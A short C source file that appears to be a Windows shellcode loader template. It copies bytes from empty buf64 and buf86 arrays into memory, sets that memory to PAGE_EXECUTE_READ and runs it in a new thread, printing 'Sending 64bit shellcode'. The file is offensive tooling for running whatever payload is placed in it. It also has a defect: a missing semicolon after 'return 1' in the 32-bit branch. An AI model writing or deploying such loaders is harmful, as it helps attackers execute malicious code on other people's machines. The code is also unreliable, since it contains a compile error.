#include <Windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int Is64Bit() {
	#if defined(_WIN64)
		return 0;
	#elif defined(_WIN32)
		return 1
	#else
		return 2;
	#endif	
}

unsigned char buf64[] = "";

unsigned int size64 = sizeof(buf64);

unsigned char buf86[] = "";

unsigned int size86 = sizeof(buf86);

int main(void) {
	int arq = Is64Bit();
	void* memory;
	BOOL rv;
	HANDLE th;
	DWORD oldprotect = 0;
	
	if (arq == 0) {
		printf("[!] Sending 64bit shellcode");
		memory = VirtualAlloc(NULL, size64, (MEM_COMMIT | MEM_RESERVE), PAGE_READWRITE);
		RtlMoveMemory(memory, buf64, size64);
		rv = VirtualProtect(memory, size64, PAGE_EXECUTE_READ, &oldprotect);
		if (rv != 0) {
			th = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)memory, 0, 0, 0);
			WaitForSingleObject(th, -1);

		}
	}
	if (arq == 1) {
		printf("[!] Sending 32bit shellcode");
		memory = VirtualAlloc(NULL, size86, (MEM_COMMIT | MEM_RESERVE), PAGE_READWRITE);
		RtlMoveMemory(memory, buf86, size86);
		rv = VirtualProtect(memory, size86, PAGE_EXECUTE_READ, &oldprotect);
		if (rv != 0) {
			th = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)memory, 0, 0, 0);
			WaitForSingleObject(th, -1);

		}
	}
	return 0;
}
